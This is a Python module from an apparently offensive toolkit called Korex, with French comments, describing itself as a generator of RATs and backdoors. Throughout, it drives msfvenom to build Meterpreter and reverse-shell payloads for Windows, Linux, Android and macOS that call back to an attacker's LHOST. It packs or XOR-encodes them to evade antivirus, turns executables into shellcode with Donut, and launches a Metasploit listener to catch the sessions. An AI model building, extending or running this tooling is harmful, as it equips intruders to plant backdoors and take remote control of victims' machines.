#!/usr/bin/env python3
# Korex - Payload Factory Module

import os
import sys
import time
import argparse
import subprocess
from datetime import datetime
from typing import List, Dict, Any, Optional

from utils.ascii_art import (
    show_module_banner,
    print_color,
    print_success,
    print_error,
    print_info,
    print_warning,
    clear_screen
)
from utils.helpers import (
    validate_ip,
    validate_port,
    ensure_dir,
    get_timestamp,
    random_string,
    hash_file
)
from utils.subprocess_wrapper import safe_subprocess, check_tool_available
from utils.logger import log
from core.config_manager import ConfigManager

class PayloadFactory:
    """
    Générateur de RATs et backdoors
    Utilise msfvenom, Donut, Veil, Shellter
    """
    
    def __init__(self):
        """Initialisation du générateur de payloads"""
        self.config = ConfigManager()
        self.name = "Payload Factory"
        self.description = "Génération de RATs et backdoors"
        
        # Répertoire de sortie
        self.payload_dir = ensure_dir(self.config.get('PATHS', 'payload_dir'))
        
        # OS supportés
        self.os_list = ['windows', 'linux', 'android', 'macos']
        self.arch_list = ['x86', 'x64']
        
        # Types de payloads
        self.payload_types = {
            'windows': {
                'meterpreter_reverse_tcp': 'windows/meterpreter/reverse_tcp',
                'meterpreter_reverse_https': 'windows/meterpreter/reverse_https',
                'shell_reverse_tcp': 'windows/shell/reverse_tcp',
                'meterpreter_reverse_tcp_x64': 'windows/x64/meterpreter/reverse_tcp'
            },
            'linux': {
                'meterpreter_reverse_tcp': 'linux/x86/meterpreter/reverse_tcp',
                'shell_reverse_tcp': 'linux/x86/shell/reverse_tcp',
                'meterpreter_reverse_tcp_x64': 'linux/x64/meterpreter/reverse_tcp'
            },
            'android': {
                'meterpreter_reverse_tcp': 'android/meterpreter/reverse_tcp',
                'meterpreter_reverse_https': 'android/meterpreter/reverse_https'
            },
            'macos': {
                'meterpreter_reverse_tcp': 'osx/x64/meterpreter/reverse_tcp',
                'shell_reverse_tcp': 'osx/x64/shell/reverse_tcp'
            }
        }
        
        # Formats de sortie
        self.formats = {
            'windows': ['exe', 'dll', 'ps1', 'vba', 'raw'],
            'linux': ['elf', 'py', 'raw'],
            'android': ['apk'],
            'macos': ['macho', 'py', 'raw']
        }
    
    def run(self):
        """Point d'entrée principal en mode interactif"""
        clear_screen()
        show_module_banner('payload')
        
        while True:
            self.show_menu()
            choice = input("\nPayload > ").strip().lower()
            
            if choice in ['back', 'b', '0']:
                break
            elif choice in ['1', 'generate']:
                self.interactive_generate()
            elif choice in ['2', 'msfvenom']:
                self.msfvenom_wizard()
            elif choice in ['3', 'donut']:
                self.donut_wizard()
            elif choice in ['4', 'obfuscate']:
                self.obfuscate_menu()
            elif choice in ['5', 'list']:
                self.list_payloads()
            elif choice in ['help', 'h']:
                self.show_help()
            else:
                print_error(f"Option invalide: {choice}")
    
    def show_menu(self):
        """Affiche le menu du module"""
        print_color("""
     ═══════════════════════════════════════════════
                   PAYLOAD FACTORY MENU             
     ═══════════════════════════════════════════════
                                                    
       [1] 🎯 Génération interactive                
       [2] ⚡ Msfvenom wizard                        
       [3] 🍩 Donut (EXE → shellcode)                
       [4] 🔒 Obfuscation                            
       [5] 📋 Voir les payloads générés              
                                                    
       [0] 🔙 Retour                                 
       [help] ❓ Aide                                
                                                    
     ═══════════════════════════════════════════════
        """, "blue")
    
    def interactive_generate(self):
        """Génération interactive de payload"""
        print_info("Génération de payload interactive")
        
        # Étape 1: Choisir l'OS
        print_color("\n📌 ÉTAPE 1: Système cible", "yellow")
        for i, os_name in enumerate(self.os_list, 1):
            print(f"  [{i}] {os_name.capitalize()}")
        
        os_choice = input("Choix (1-4): ").strip()
        try:
            os_idx = int(os_choice) - 1
            target_os = self.os_list[os_idx]
        except:
            print_error("Choix invalide, utilisation de Windows par défaut")
            target_os = 'windows'
        
        # Étape 2: Architecture
        print_color("\n📌 ÉTAPE 2: Architecture", "yellow")
        for i, arch in enumerate(self.arch_list, 1):
            print(f"  [{i}] {arch}")
        
        arch_choice = input("Choix (défaut: x64): ").strip() or "2"
        target_arch = self.arch_list[int(arch_choice) - 1] if arch_choice in ['1','2'] else 'x64'
        
        # Étape 3: Type de payload
        print_color("\n📌 ÉTAPE 3: Type de payload", "yellow")
        payloads = self.payload_types[target_os]
        payload_items = list(payloads.items())
        
        for i, (name, _) in enumerate(payload_items, 1):
            print(f"  [{i}] {name}")
        
        payload_choice = input("Choix (défaut: 1): ").strip() or "1"
        payload_name, payload_value = payload_items[int(payload_choice) - 1]
        
        # Étape 4: LHOST
        print_color("\n📌 ÉTAPE 4: LHOST (votre IP)", "yellow")
        default_lhost = self.config.get('PAYLOAD', 'default_lhost')
        lhost = input(f"LHOST [défaut: {default_lhost}]: ").strip() or default_lhost
        
        if not validate_ip(lhost) and lhost != '0.0.0.0':
            print_warning(f"IP {lhost} peut être invalide")
        
        # Étape 5: LPORT
        print_color("\n📌 ÉTAPE 5: LPORT", "yellow")
        default_lport = self.config.get('PAYLOAD', 'default_lport')
        lport = input(f"LPORT [défaut: {default_lport}]: ").strip() or default_lport
        
        try:
            int(lport)
        except:
            print_error("Port invalide")
            return
        
        # Étape 6: Format
        print_color("\n📌 ÉTAPE 6: Format de sortie", "yellow")
        formats = self.formats[target_os]
        for i, fmt in enumerate(formats, 1):
            print(f"  [{i}] {fmt}")
        
        fmt_choice = input(f"Choix (défaut: 1): ").strip() or "1"
        output_format = formats[int(fmt_choice) - 1]
        
        # Étape 7: Obfuscation
        print_color("\n📌 ÉTAPE 7: Niveau d'obfuscation", "yellow")
        print("  [1] Aucune")
        print("  [2] Légère (UPX)")
        print("  [3] Moyenne (encodeur)")
        print("  [4] Lourde (multiple)")
        
        obf_choice = input("Choix (défaut: 1): ").strip() or "1"
        
        # Générer le payload
        self.generate_payload(
            target_os, target_arch, payload_value,
            lhost, lport, output_format, obf_choice
        )
    
    def generate_payload(self, target_os, target_arch, payload_type,
                        lhost, lport, output_format, obf_level):
        """
        Génère un payload avec msfvenom
        
        Args:
            target_os (str): OS cible
            target_arch (str): Architecture
            payload_type (str): Type de payload msfvenom
            lhost (str): IP du listener
            lport (str): Port du listener
            output_format (str): Format de sortie
            obf_level (str): Niveau d'obfuscation
        """
        timestamp = get_timestamp()
        random_name = random_string(8)
        output_file = f"{self.payload_dir}/{target_os}_{random_name}_{timestamp}.{output_format}"
        
        print_info("Génération du payload en cours...")
        
        # Construire la commande msfvenom
        cmd = [
            "msfvenom",
            "-p", payload_type,
            f"LHOST={lhost}",
            f"LPORT={lport}",
            "-f", output_format,
            "-o", output_file
        ]
        
        if target_arch == 'x64' and 'x64' not in payload_type:
            cmd.insert(2, "-a x64")
        
        try:
            # Vérifier que msfvenom est disponible
            if not check_tool_available('msfvenom'):
                print_error("msfvenom non trouvé. Installez Metasploit.")
                return
            
            # Exécuter msfvenom
            result = safe_subprocess(cmd, timeout=30, capture_output=True)
            
            if result.returncode == 0:
                print_success(f"Payload généré: {output_file}")
                
                # Appliquer l'obfuscation si demandée
                if obf_level != "1":
                    self.apply_obfuscation(output_file, obf_level)
                
                # Afficher les infos
                file_size = os.path.getsize(output_file)
                file_hash = hash_file(output_file)
                
                print_color("\n📊 INFORMATIONS DU PAYLOAD:", "cyan", True)
                print(f"  • Fichier: {output_file}")
                print(f"  • Taille: {file_size} bytes")
                print(f"  • SHA256: {file_hash[:64]}")
                print(f"  • LHOST: {lhost}")
                print(f"  • LPORT: {lport}")
                
                # Proposer de démarrer un listener
                start_listener = input("\nDémarrer un listener automatiquement? (y/N): ").lower()
                if start_listener == 'y':
                    self.start_listener(payload_type, lhost, lport)
            else:
                print_error(f"Erreur msfvenom: {result.stderr}")
        
        except Exception as e:
            print_error(f"Erreur: {e}")
    
    def msfvenom_wizard(self):
        """Assistant msfvenom avec plus d'options"""
        print_info("Mode expert msfvenom")
        
        cmd = input("Options msfvenom (ex: -p windows/meterpreter/reverse_tcp LHOST=10.0.0.1 LPORT=4444 -f exe -o payload.exe): ").strip()
        
        if not cmd:
            return
        
        # Construire la commande complète
        full_cmd = f"msfvenom {cmd}"
        
        print_info(f"Exécution: {full_cmd}")
        
        try:
            result = safe_subprocess(full_cmd, shell=True, timeout=30, capture_output=True)
            
            if result.returncode == 0:
                print_success("Payload généré avec succès!")
                print(result.stdout)
            else:
                print_error(f"Erreur: {result.stderr}")
        
        except Exception as e:
            print_error(f"Erreur: {e}")
    
    def donut_wizard(self):
        """Convertit un EXE en shellcode avec Donut"""
        print_info("Conversion EXE → shellcode avec Donut")
        
        exe_path = input("Chemin vers l'exécutable: ").strip()
        
        if not os.path.exists(exe_path):
            print_error("Fichier non trouvé")
            return
        
        output_file = input("Fichier de sortie (défaut: shellcode.bin): ").strip() or "shellcode.bin"
        
        cmd = ["donut", "-i", exe_path, "-o", output_file]
        
        try:
            result = safe_subprocess(cmd, capture_output=True)
            
            if result.returncode == 0:
                print_success(f"Shellcode généré: {output_file}")
            else:
                print_error(f"Erreur: {result.stderr}")
        
        except Exception as e:
            print_error(f"Erreur: {e}")
    
    def obfuscate_menu(self):
        """Menu d'obfuscation"""
        print_info("Options d'obfuscation")
        
        print("""
    [1] UPX Packer
    [2] Encodeur personnalisé (XOR)
    [3] Veil (si installé)
    [4] Shellter (si installé)
        """)
        
        choice = input("Choix: ").strip()
        
        payload_file = input("Fichier à obfusquer: ").strip()
        if not os.path.exists(payload_file):
            print_error("Fichier non trouvé")
            return
        
        self.apply_obfuscation(payload_file, choice)
    
    def apply_obfuscation(self, filepath: str, level: str):
        """
        Applique l'obfuscation à un fichier
        
        Args:
            filepath (str): Chemin du fichier
            level (str): Niveau d'obfuscation
        """
        if level == "2" or level == "2":
            # UPX
            if check_tool_available('upx'):
                print_info("Application de UPX...")
                output = filepath.replace('.exe', '_upx.exe')
                cmd = ["upx", "--best", filepath, "-o", output]
                
                try:
                    result = safe_subprocess(cmd, capture_output=True)
                    if result.returncode == 0:
                        print_success(f"UPX appliqué: {output}")
                    else:
                        print_error(f"Erreur UPX: {result.stderr}")
                except Exception as e:
                    print_error(f"Erreur: {e}")
            else:
                print_warning("UPX non installé")
        
        elif level == "3" or level == "3":
            # Encodeur XOR simple
            print_info("Application d'un encodeur XOR...")
            self.simple_xor_encode(filepath)
        
        elif level == "4" or level == "4":
            # Multiple
            print_info("Obfuscation multiple...")
            # À implémenter
    
    def simple_xor_encode(self, filepath: str):
        """
        Encodeur XOR simple (démonstration)
        
        Args:
            filepath (str): Chemin du fichier
        """
        try:
            with open(filepath, 'rb') as f:
                data = f.read()
            
            key = 0x55  # Clé XOR simple
            encoded = bytes([b ^ key for b in data])
            
            output = filepath.replace('.exe', '_xor.exe')
            with open(output, 'wb') as f:
                f.write(encoded)
            
            print_success(f"Encodage XOR terminé: {output}")
        
        except Exception as e:
            print_error(f"Erreur encodage: {e}")
    
    def start_listener(self, payload_type: str, lhost: str, lport: str):
        """
        Démarre un listener Metasploit
        
        Args:
            payload_type (str): Type de payload
            lhost (str): IP d'écoute
            lport (str): Port d'écoute
        """
        print_info("Démarrage du listener Metasploit...")
        
        # Créer un fichier de resource temporaire
        rc_content = f"""
use exploit/multi/handler
set payload {payload_type}
set LHOST {lhost}
set LPORT {lport}
set ExitOnSession false
exploit -j
        """
        
        rc_file = f"/tmp/korex_listener_{get_timestamp()}.rc"
        with open(rc_file, 'w') as f:
            f.write(rc_content)
        
        cmd = ["msfconsole", "-q", "-r", rc_file]
        
        print_info(f"Listener démarré en arrière-plan")
        print_info(f"Fichier resource: {rc_file}")
        
        # Lancer en arrière-plan
        import subprocess
        subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    
    def list_payloads(self):
        """Liste les payloads générés"""
        print_info("Payloads générés:")
        
        files = []
        for f in os.listdir(self.payload_dir):
            if os.path.isfile(os.path.join(self.payload_dir, f)):
                size = os.path.getsize(os.path.join(self.payload_dir, f))
                mtime = datetime.fromtimestamp(
                    os.path.getmtime(os.path.join(self.payload_dir, f))
                )
                files.append((f, size, mtime))
        
        if not files:
            print_warning("Aucun payload trouvé")
            return
        
        # Trier par date (plus récent d'abord)
        files.sort(key=lambda x: x[2], reverse=True)
        
        for i, (f, size, mtime) in enumerate(files[:10], 1):
            size_str = f"{size/1024:.1f} KB" if size < 1024*1024 else f"{size/(1024*1024):.1f} MB"
            print(f"  [{i}] {f} ({size_str}) - {mtime.strftime('%Y-%m-%d %H:%M')}")
    
    def show_help(self):
        """Affiche l'aide du module"""
        print_color("""
    PAYLOAD FACTORY - AIDE
    ═══════════════════════

    Commandes disponibles:
      generate  → Génération interactive
      msfvenom  → Mode expert msfvenom
      donut     → Convertir EXE en shellcode
      obfuscate → Obfusquer un payload
      list      → Voir les payloads générés
      back      → Retour au menu principal
      help      → Cette aide

    Obfuscation:
      • UPX: Compression d'exécutables
      • XOR: Encodage simple
      • Veil: Framework d'évasion
      • Shellter: Injection dynamique

    Exemples:
      • Payload Windows: generate
      • Payload Linux: generate → choisir Linux
      • Obfuscation: obfuscate → UPX
        """, "yellow")
    
    def run_command_mode(self, args: List[str]):
        """
        Mode commande unique
        
        Args:
            args (List[str]): Arguments de la ligne de commande
        """
        parser = argparse.ArgumentParser(description='Générateur de payloads')
        parser.add_argument('--os', required=True, choices=self.os_list, help='OS cible')
        parser.add_argument('--arch', choices=self.arch_list, default='x64', help='Architecture')
        parser.add_argument('--lhost', required=True, help='IP du listener')
        parser.add_argument('--lport', required=True, help='Port du listener')
        parser.add_argument('--type', default='meterpreter_reverse_tcp', help='Type de payload')
        parser.add_argument('--obfuscate', choices=['none', 'light', 'medium', 'heavy'], default='none')
        parser.add_argument('--format', help='Format de sortie')
        parser.add_argument('--output', help='Fichier de sortie')
        
        try:
            parsed = parser.parse_args(args)
            
            # Trouver le payload msfvenom
            payload_value = self.payload_types[parsed.os].get(
                parsed.type,
                self.payload_types[parsed.os]['meterpreter_reverse_tcp']
            )
            
            # Déterminer le format
            if not parsed.format:
                parsed.format = self.formats[parsed.os][0]
            
            # Générer
            self.generate_payload(
                parsed.os, parsed.arch, payload_value,
                parsed.lhost, parsed.lport,
                parsed.format, 
                {'none': '1', 'light': '2', 'medium': '3', 'heavy': '4'}[parsed.obfuscate]
            )
        
        except SystemExit:
            pass
        except Exception as e:
            print_error(f"Erreur: {e}")


# Instance globale
_payload = None

def run():
    """Point d'entrée pour le module"""
    global _payload
    if _payload is None:
        _payload = PayloadFactory()
    _payload.run()

def run_command_mode(args):
    """Mode commande unique"""
    global _payload
    if _payload is None:
        _payload = PayloadFactory()
    _payload.run_command_mode(args)